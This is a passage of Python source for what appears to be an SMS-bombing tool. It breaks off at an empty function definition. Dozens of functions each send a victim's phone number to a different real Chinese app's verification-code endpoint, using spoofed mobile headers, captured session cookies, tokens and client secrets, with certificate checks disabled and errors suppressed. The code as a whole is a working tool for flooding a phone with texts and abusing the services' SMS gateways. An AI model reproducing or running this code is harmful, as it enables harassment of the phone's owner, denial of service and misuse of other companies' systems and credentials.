    v11 = 'https://95598.csg.cn/mp/ucs/ma/component/common/sendMsgValidation'
    v12 = {'content-type': 'application/json', 'x-auth-token': '86F9DBA192DAB82DEC2C3E0D1AA348B2', 'channelcode': '4', 'X-Tingyun': 'c=A|jINjlHhHPkA;', 'Accept-Charset': 'UTF-8', 'referer': 'https://0000000000000111.95598.csg.cn/0000000000000111/1.0.32.0/index.html#/pages/index/index', 'Cookie': 'route=195d7d43be3a20c5ee27b54170508237; AlteonP=CM1cAj6lWgpWBDJRUQXrfw$$; AlteonP=CQdBIT6lWgrC1bsdAZsQUg$$; CAMSID=86F9DBA192DAB82DEC2C3E0D1AA348B2', 'User-Agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/105.0.5195.148 MYWeb/0.11.0.250728104400 UWS/3.22.2.9999 UCBS/3.22.2.9999_220000000000 Safari/537.36 AlipayDefined AriverApp(mPaaSClient/10.2.8) MiniProgram Language/zh-Hans', 'X-Tingyun-Id': '4gA5HRiCw8g;c=2;r=450655788;', 'Host': '95598.csg.cn', 'Connection': 'Keep-Alive'}
    v15 = {'phoneNumber': phone, 'vcType': '1'}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_113(phone):
    v11 = 'https://api.bhci.org.cn/reg/SendPhoneSms'
    v12 = {'Content-Type': 'application/x-www-form-urlencoded', 'Host': 'api.bhci.org.cn', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/4.5.0'}
    v15 = {'userphone': phone, 'type': '1'}
    try:
        requests.post(v11, data=v15, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_114(phone):
    v11 = 'https://m.qdjk.cn/opm-account/api/v2/auth/sms/send'
    v12 = {'platform': '2', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 (Immersed/28.0) Html5Plus/1.0', 'Content-Type': 'application/json', 'Host': 'm.qdjk.cn', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v15 = {'mobile': phone, 'type': 1, 'code': 'uh@PPVEQ^AlER'}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_115(phone):
    v11 = 'https://qmbabys.com/api/Sms/send'
    v12 = {'token': '', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Content-Type': 'application/x-www-form-urlencoded', 'Host': 'qmbabys.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v15 = {'url': 'Sms%2Fsend', 'method': 'post', 'mobile': phone, 'event': 'login', 'comefrom': 'app', 'timestamp': '1784626924', 'userid': 'undefined', 'randnum': '', 'apitoken': '', 'versioncode': '348', 'wgtversion': '3.4.8'}
    try:
        requests.post(v11, data=v15, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_116(phone):
    v11 = 'https://api.doctorbella.cn/ai-companion/member/login/code'
    v12 = {'Accept': 'application/json, text/plain, */*', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 (Immersed/28.0) Html5Plus/1.0', 'Content-Type': 'application/json', 'Host': 'api.doctorbella.cn', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v15 = {'mobile': f'+86{phone}', 'version': '1.1.12', 'extension': {'platform': 'android', 'terminal': 'vivo-14', 'uniPlatform': 'app', 'oaid': '97593b844370ce7adf3985123c81b89c122629a7e443ff70700866f66279391d'}}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_117(phone):
    v11 = f'https://app.finance.sina.com.cn/user/phone/sendsms?phone={phone}&chwm=34050_0001&wm=b122&from=7049995012&aid=&deviceid=fc04276cb40a6efe&version=10.6.0.1'
    v12 = {'not_cache_flag': 'true', 'User-Agent': 'sinafinance__10.6.0.1__android__fc04276cb40a6efe__14__vivo+iPA2375', 'SN-REQID': '1784637824669b517e6f83040', 'Host': 'app.finance.sina.com.cn', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    try:
        requests.get(v11, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_118(phone):
    v11 = 'http://v3.wufazhuce.com:8000/api/super/sms/send'
    v14 = {'channel': 'google', 'mobile': phone, 'sign': '6b9f927f572415e510f767691f1e73aa', 'type': '2', 'version': '5.5.2', 'uuid': '2ec5c8d6e6bb534a5a9e2e393b475d7b5', 'platform': 'android'}
    v12 = {'Content-Type': 'application/x-www-form-urlencoded', 'Host': 'v3.wufazhuce.com:8000', 'Connection': 'Keep-Alive', 'User-Agent': 'android-async-http/2.0 (http://loopj.com/android-async-http)', 'Accept-Encoding': 'gzip'}
    v15 = {'mobile': phone, 'type': '2'}
    try:
        requests.post(v11, params=v14, data=v15, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_119(phone):
    v11 = 'https://cbc.iuoooo.com/Jinher.AMP.CBC.SV.UserSV.svc/AccountGenAuthCodePhoneWithAppId'
    v12 = {'Cache-Control': 'max-age=5', 'ApplicationContext': 'eyJFbXBsb3llZUlkIjoiMDAwMDAwMDAtMDAwMC0wMDAwLTAwMDAtMDAwMDAwMDAwMDAwIiwiTG9naW5DdXJyZW50Q3VsdHVyZSI6MCwiTG9naW5EZXBhcnRtZW50IjoiMDAwMDAwMDAtMDAwMC0wMDAwLTAwMDAtMDAwMDAwMDAwMDAwIiwiTG9naW5PcmciOiIwMDAwMDAwMC0wMDAwLTAwMDAtMDAwMC0wMDAwMDAwMDAwMDAiLCJMb2dpblRlbmFudElkIjoiMDAwMDAwMDAtMDAwMC0wMDAwLTAwMDAtMDAwMDAwMDAwMDAwIiwiTG9naW5UaW1lIjoiL0RhdGUoMTc4NDg4MDc4MDU1MyswODAwKS8iLCJMb2dpblVzZXJDb2RlIjoiZmZmZmZmZmYtZThjNy1kNTM3LWZmZmYtZmZmZmVmMDVhYzRhQDAyOjAwOjAwOjAwOjAwOjAwIiwiTG9naW5Vc2VySUQiOiJmZDc1ZjBmYi04MGFhLTQyNjUtYjYzMy1lYzY5N2EyMDZjYTIiLCJTZXNzaW9uSUQiOiI2YzhhMTkwNy0xMzJiLTRkY2MtYjY5Yi1iMGE0M2U5NmZhMWUifQ==', 'Content-Type': 'application/json; charset=utf-8', 'Host': 'cbc.iuoooo.com', 'User-Agent': 'okhttp/3.10.0'}
    v15 = {'GenAuthCodeType': 0, 'changeAccountDTO': {'AppId': '95c16a72-86ff-41fb-b09a-01680dad71d7', 'AreaCode': '', 'GenAuthCodeType': 3, 'NewAccount': phone}}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_120(phone):
    v11 = 'https://sso.gzygxy.com/verify-code/get'
    v12 = {'user-agent': 'Dart/2.17 (dart:io)', 'version': '383', 'app-code': 'android-user', 'host': 'sso.gzygxy.com', 'content-type': 'application/json; charset=utf-8'}
    v15 = {'param': {'mobile': phone, 'existUserVerify': False}, 'type': 'SMS_VERIFY_CODE_V3'}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_121(phone):
    v11 = 'https://api.limaocx.com/api/pass/common/idCode/send'
    v12 = {'Cookie': 'acw_tc=781bad3e17851252178132576e4439766c80528af257b5bb8a7ec9a518ff43', 'APPID': '10202', 'X-Client-Appid': '10202', 'appVersion': '2000700', 'deviceVersion': 'vivo-vivo-iPA2375-14', 'deviceToken': '61f9dd64930550e3', 'deviceType': '1', 'Content-Type': 'application/x-www-form-urlencoded', 'Host': 'api.limaocx.com', 'User-Agent': 'okhttp/3.11.0'}
    v15 = {'type': '1', 'mobile': phone, 'sign': '0F50D644121281B25CE5F5519A3B35BA', 'appid': 'c543eae4aa0a49fdab3ed761f6345001', 'noncestr': str(int(time.time() * 1000))}
    try:
        requests.post(v11, data=v15, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_122(phone):
    v11 = 'https://gateway.cbyyk.com/member/sms/send/code'
    v12 = {'Authorization': '', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Content-Type': 'application/json', 'Host': 'gateway.cbyyk.com'}
    v15 = {'mobile': phone, 'type': '1'}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_123(phone):
    v11 = 'http://tcapp.chuangyinzi.com/api/code/getcode'
    v12 = {'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp-okgo/jeasonlzy', 'Accept-Language': 'zh-CN,zh;q=0.8', 'Content-Type': 'application/x-www-form-urlencoded', 'Host': 'tcapp.chuangyinzi.com', 'Connection': 'Keep-Alive'}
    v15 = {'appType': '2', 'appVersion': '3.2.4', 'phone': phone, 'codeType': '0'}
    try:
        requests.post(v11, data=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_124(phone):
    v11 = 'https://gateway.tangke2023.com/gateway/tangk-user/sms/getVerifyCode'
    v12 = {'Accept-Encoding': 'gzip', 'User-Agent': 'Dart/3.9 (dart:io)', 'system': 'Android', 'version': '2.3.2', 'model': 'prd', 'channel': 'vivo', 'authorization': '', 'content-type': 'application/json', 'Host': 'gateway.tangke2023.com', 'Connection': 'Keep-Alive'}
    v15 = {'mobile': phone}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_125(phone):
    v11 = 'https://app.robopoet.com/api/v1/users/send-code'
    v12 = {'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/5.4.0', 'deviceType': 'vivo_iPA2375', 'appVersion': '1.2.42', 'channel': 'vivo', 'ua': 'Dalvik/2.1.0 (Linux; U; Android 14; iPA2375 Build/UP1A.231005.007)', 'locale': 'zh', 'deviceId': '', 'platform': 'android', 'authorization': '', 'osVersion': '34', 'appLocation': 'Asia/Shanghai', 'refresh-token': '', 'oaid': '', 'Content-Type': 'application/json; charset=utf-8', 'Host': 'app.robopoet.com', 'Connection': 'Keep-Alive'}
    v15 = {'account': phone, 'countryCode': '86'}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_126(phone):
    v11 = 'https://hxj.hhsyl.com/cofoe/app/api/sendVerificationCode'
    v12 = {'Accept-Encoding': 'gzip', 'User-Agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'requestSource': 'internal', 'X-Access-Token': '', 'X-Locale-Lang': 'zh-Hans', 'Content-Type': 'application/json', 'Host': 'hxj.hhsyl.com', 'Connection': 'Keep-Alive'}
    v15 = {'phone': phone, 'smsMode': 1, 'language': 'zh-Hans'}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_127(phone):
    v11 = 'https://mall-api.linqi0518.cn/mall/api/appLogin/sms'
    v12 = {'Accept-Encoding': 'gzip', 'User-Agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 (Immersed/28.0) Html5Plus/1.0', 'Channel-Source': '2', 'bizPlatform': '2', 'osType': 'Android', 'App-Version': '5.27', 'version': '5.27', 'App-Version-Code': '1036', 'Content-Type': 'application/json', 'Host': 'mall-api.linqi0518.cn', 'Connection': 'Keep-Alive'}
    v15 = {'phone': phone}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_128(phone):
    import time
    v11 = f'http://www.tanwan.com/api/reg_json_2019.php?act=3&phone={phone}&callback=jQuery112003247368730630804_{int(time.time() * 1000)}&_={int(time.time() * 1000)}'
    v12 = {'User-Agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36'}
    try:
        requests.get(v11, headers=v12, timeout=10)
    except:
        pass

def send_129(phone):
    v11 = 'http://www.njzmpai.com/prod-api/common/auth/sendPhoneVerificationCode'
    v12 = {'Accept-Encoding': 'gzip', 'User-Agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app (Immersed/28.0) Html5Plus/1.0', 'Host': 'www.njzmpai.com', 'Connection': 'Keep-Alive'}
    v14 = {'phone': phone}
    try:
        requests.get(v11, params=v14, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_130(phone):
    v11 = 'https://ac18pro.icamra.com/api/users/account/captcha'
    v12 = {'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/3.12.8', 'Authorization': 'fcz4wo9mxt115h7kxybcv148xhzsfcwl', 'AnjClientInfo': '{"clientLanguage":"zh-CN","clientVersion":"5.2.4","clientKind":"Android"}', 'Content-Type': 'application/json;charset=utf-8', 'Host': 'ac18pro.icamra.com', 'Connection': 'Keep-Alive'}
    v14 = {'action': 'REGISTER'}
    v15 = {'clientId': 'bb636806d4c8486da5e759856cf5aa1d', 'accountName': phone, 'clientSecret': 'f48b8985b57746ac8f4cdfc0f2c9a44a', 'language': 'zh-CN'}
    try:
        requests.post(v11, params=v14, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_211(phone):
    v11 = 'https://pfm.qlbeoka.com/auth/phoneCode'
    v12 = {'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/4.11.0', 'source': '1', 'versionCode': '29', 'language': '1', 'Content-Type': 'application/json; charset=UTF-8', 'Host': 'pfm.qlbeoka.com', 'Connection': 'Keep-Alive'}
    v15 = {'phone': phone, 'type': 1}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_132(phone):
    v11 = 'https://prodappv2.niujinxiaoying.com/api/sms/verification-code'
    v12 = {'Accept-Encoding': 'gzip', 'User-Agent': 'Android 14, level 34; ROM Vivo/FuntouchOS; vivo iPA2375; version 3.0.0.0', 'Authorization': 'Bearer', 'Content-Type': 'application/json; charset=utf-8', 'Host': 'prodappv2.niujinxiaoying.com', 'Connection': 'Keep-Alive'}
    v15 = {'phoneNumber': phone}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_133(phone):
    v11 = 'https://mplay-api.shifoukeji.com/api/sms'
    v12 = {'Host': 'mplay-api.shifoukeji.com', 'Connection': 'keep-alive', 'Accept': 'application/json, text/plain, */*', 'User-Agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36', 'Content-Type': 'application/json', 'Origin': 'https://fr-static.fafuruidj.com', 'X-Requested-With': 'com.farui.esports', 'Sec-Fetch-Site': 'cross-site', 'Sec-Fetch-Mode': 'cors', 'Sec-Fetch-Dest': 'empty', 'Referer': 'https://fr-static.fafuruidj.com/', 'Accept-Encoding': 'gzip, deflate', 'Accept-Language': 'zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7'}
    v15 = {'phone': phone}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_134(phone):
    v11 = 'https://jy.mpsj99.com/api/sms/send'
    v12 = {'device-id': 'android_0c53c6db35dc0fb4', 'token': '', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app (Immersed/28.0) Html5Plus/1.0', 'Content-Type': 'application/json', 'Host': 'jy.mpsj99.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'Cookie': 'SERVERID=b999b91d448b2f0996831281c28c4a8f|1789088412|1789088410'}
    v15 = {'event': 'mobilelogin', 'mobile': phone}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_135(phone):
    v11 = f'https://master.huishare.com/api.php?s=&s=User%2Fverify&version=2&phone={phone}&type=1'
    v12 = {'Host': 'master.huishare.com', 'Connection': 'Keep-Alive', 'User-Agent': 'Mozilla/5.0 (Linux; U; Android 14; zh-cn; iPA2375 Build/UP1A.231005.007) AppleWebKit/533.1 (KHTML, like Gecko) Version/4.0 Mobile Safari/533.1', 'Accept-Encoding': 'gzip'}
    try:
        requests.post(v11, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_136(phone):
    v11 = 'https://z8zl2oyv.qiaowenai.com/api/sms/sendCode'
    v12 = {'version': '1.9.0', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app (Immersed/28.0) Html5Plus/1.0', 'Content-Type': 'application/json', 'Host': 'z8zl2oyv.qiaowenai.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v15 = {'scene': 'YZMDL', 'mobile': phone}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_137(phone):
    v11 = f'https://api.qijulive.com/api/client/base/send_sms_code?mobile={phone}'
    v12 = {'user-agent': 'Dart/2.19 (dart:io)', 'accept-encoding': 'gzip', 'host': 'api.qijulive.com'}
    try:
        requests.get(v11, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_138(phone):
    v11 = 'https://a.shop-astar.com/wapapi/login/getVerificationCode'
    v12 = {'Version': '1.0.0', 'Accept': '*/*', 'Access-Control-Allow-Headers': 'X-Requested-With', 'Access-Control-Allow-Origin': '*', 'apptype': 'android', 'appversion': '33', 'appversionname': '1.6.6', 'Cache-Control': 'max-age=60', 'Connection': 'keep-alive', 'Cookie': 'PHPSESSID=5a51ee502810d07e93311e0f358bfa16', 'sign': '50dd1594e1eacf0a8c325dbfe0502c64', 'user-cookie': 'PHPSESSID=5a51ee502810d07e93311e0f358bfa16', 'Vary': 'Accept-Encoding', 'X-Requested-With': 'XMLHttpRequest', 'Content-Type': 'application/json; charset=UTF-8', 'Host': 'a.shop-astar.com', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/4.10.0'}
    v15 = {'mobile': phone, 'type': 'register'}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_139(phone):
    v11 = 'https://www.gaolihe.com/prod-api/auth/sendSms'
    v12 = {'Authorization': '', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app (Immersed/28.0) Html5Plus/1.0', 'Content-Type': 'application/json', 'Host': 'www.gaolihe.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v15 = {'username': phone, 'type': 'register'}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_140(phone):
    v11 = f'https://data.mijiaoyu.cn/service/sms/send?mobile={phone}&type=2'
    v12 = {'user-agent': 'Dart/3.4 (dart:io)', 'accept-encoding': 'gzip', 'cookie': 'acw_tc=6a0f8be917886738761925560e4cbcf8e79afc57fa703701978c0899e3329c', 'entrance': 'rlos-app', 'host': 'data.mijiaoyu.cn', 'content-type': 'application/json;charset=utf-8', 'token': ''}
    try:
        requests.get(v11, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_141(phone):
    v11 = 'https://api.fengmiantech.cn/app/auth/code/send'
    v12 = {'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Content-Type': 'application/x-www-form-urlencoded', 'Host': 'api.fengmiantech.cn', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v15 = {'mobile': phone}
    try:
        requests.post(v11, data=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_142(phone):
    v11 = 'https://xj.kingsmith.com.cn/V0.1/index.php'
    v12 = {'user-agent': 'Dart/3.11 (dart:io)', 'imei': 'UP1A.231005.007', 'timezoneoffset': '8', 'accept-encoding': 'gzip', 'channel': 'KSFit', 'buildnumber': '5263', 'content-type': 'application/json', 'timezoneoffsetminute': '480', 'country': 'CN', 'language': 'zh_CN', 'appver': '6.2.1', 'host': 'xj.kingsmith.com.cn', 'timezonename': 'CST'}
    v15 = {'service': 'sms.get', 'phone': phone, 'handle': '1'}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_172(phone):
    v11 = 'https://api-app.jixiangedus.com/userApi/app/user/sendVerificationCode'
    v12 = {'applicationId': 'com.shufan.guanshuwh', 'appInfo': 'appName=%E8%A7%82%E4%B9%A6%E6%96%87%E5%8C%96&bundleId=com.shufan.guanshuwh&versionName=1.0.0&versionCode=1&osType=Android&uid=11494&device=iPA2375&osVersion=14', 'Content-Type': 'application/json;charset=UTF-8', 'Host': 'api-app.jixiangedus.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/4.11.0'}
    v15 = {'mobile': phone, 'nationCode': '86'}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_144(phone):
    v11 = 'https://jd.gongfudou.com/api/v1/mobile_codes'
    v12 = {'login-key': 'send-code-value', 'app_type': '0', 'HagentiVersion': '58', 'AppVersion': '58', 'Platform': 'hagenti_android', 'Authorization': 'Token token=', 'GfdUserAgent': 'printer:null-null service_sn:null app_version:3.4.2 brand:vivo model:iPA2375 os:Android os_version:14', 'User-Agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36', 'Content-Type': 'application/x-www-form-urlencoded', 'Host': 'jd.gongfudou.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v15 = {'mobile': phone}
    try:
        requests.post(v11, data=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_145(phone):
    v11 = 'https://api-bus.lsym.cn/sam/phone/send/code'
    v12 = {'user-agent': 'Dart/3.8 (dart:io)', 'systemtimestamp': '1788700428', 'businessside': '2', 'version': '1.0.0', 'accept-encoding': 'gzip', 'channel': '22', 'systemsign': 'c695aa0dd346dff29f51dde1d87ae236a4496967', 'host': 'api-bus.lsym.cn', 'x-trace-id': 'eee7299d-5cb4-49a6-a905-413e984ff6f1', 'content-type': 'application/json', 'x-app-version': '1.6.4'}
    v15 = {'phone': phone, 'codeEnum': 1}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_146(phone):
    v11 = f'https://taichi.chint.com:6443/eam/api-sms-code/sendSms?phone={phone}'
    v12 = {'Host': 'taichi.chint.com:6443', 'Connection': 'keep-alive', 'Accept': 'application/json, text/plain, */*', 'User-Agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36', 'Origin': 'https://taichi.chint.com:6443', 'X-Requested-With': 'cn.appliedata.photovoltaicstar', 'Sec-Fetch-Site': 'same-origin', 'Sec-Fetch-Mode': 'cors', 'Sec-Fetch-Dest': 'empty', 'Referer': 'https://taichi.chint.com:6443/', 'Accept-Encoding': 'gzip, deflate', 'Accept-Language': 'zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7', 'Cookie': 'SECKEY_ABVK=VVSGKLmvLcbiovveJ9cBEVEaTbFWE4Nt06tMnXj4A44%3D; BMAP_SECKEY=5XniJm9NKVcE3AlPchVQ_4WHdwRLs-0Zs-k30OL4AgTYX_dQqBJtKSN7KsXTAqOWygHSCbPIRRoJOkwF-dWfayIQoN8uGaMhn4bkpTVvgIW1A91B59b7RnoehkMX5wVOQnLQdgXTyo63rN8ZuaLssC0cKtf7kyYOjGP2q1cX9i3ObTGrFN0ND88UuBicZpwQ; SESSION=d562e9c7-8383-4aae-b78c-c7884d1d14e4'}
    try:
        requests.post(v11, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_147(phone):
    v11 = f'https://release.bshss.com/api/member/auth/phone/code?phone={phone}'
    v12 = {'token': '', 'Host': 'release.bshss.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/4.12.0'}
    try:
        requests.get(v11, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_148(phone):
    v11 = 'https://hms-ydapi.huapudao.com/yidao/mapp/global/verification_code/send_verification_code'
    v12 = {'Content-Type': 'application/x-www-form-urlencoded', 'Host': 'hms-ydapi.huapudao.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/4.9.0'}
    v15 = {'platform': '1', 'platform_system_version': '14', 'machine_type': 'vivo iPA2375', 'app_version': '0.1.9', 'api_version': '1', 'net_type': '', 'phone': phone, 'send_type': '3'}
    try:
        requests.post(v11, data=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_149(phone):
    v11 = f'https://api.wandao.info/api/v1/front/auth/sms/{phone}?defaultRegion='
    v12 = {'appVersion': '1.0.0', 'x-client-version': '1.0.0', 'osVersion': 'Android 14', 'channel': '1', 'client-type': '2', 'model': 'iPA2375', 'packageName': 'com.wandao.app', 'deviceId': '65B1772550C2E4F2881566E97F5C2FE5', 'appChannel': 'MI', 'platform': 'android', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 (Immersed/28.0) Html5Plus/1.0', 'Host': 'api.wandao.info', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'Cookie': 'acw_tc=7030902817890261525895223e2d716015d0b0f44234bd52f3aebbf1c2; cdn_sec_tc=7030902817890261525895223e2d716015d0b0f44234bd52f3aebbf1c2'}
    try:
        requests.get(v11, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_150(phone):
    v11 = 'http://wx.cnctzjx.cn:8089/prod-api/phone/verifyCode/send'
    v12 = {'Authorization': 'Bearer', 'Accept-Language': 'zh-CN', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Content-Type': 'application/json', 'Host': 'wx.cnctzjx.cn:8089', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v15 = {'account': phone}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_151(phone):
    v11 = 'https://api.shecarefertility.com/ThermometerV2/veri/getCodeV3'
    v12 = {'Accept': 'application/json', 'User-Agent': 'shecare/7.4.4 (iPA2375; Android 14)', 'Device-Token': 'ffffffff-e8c7-d537-ffff-ffffef05ac4a', 'authToken': '', 'Content-Type': 'application/json', 'Host': 'api.shecarefertility.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v15 = {'phoneNumber': phone, 'type': 1}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_152(phone):
    v11 = 'http://43.143.148.105:31061/api/auth/sendCode'
    v12 = {'X-Device-Id': 'd_mu20qyxp_yb10c0co', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Content-Type': 'application/json', 'Host': '43.143.148.105:31061', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v15 = {'phone': phone, 'scene': 'register'}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_153(phone):
    v11 = 'https://dg.huajiaxianhua.com/addons/shopro/sms/send'
    v12 = {'platform': 'App', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Content-Type': 'application/json', 'Host': 'dg.huajiaxianhua.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v15 = {'mobile': phone, 'event': 'register'}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_154(phone):
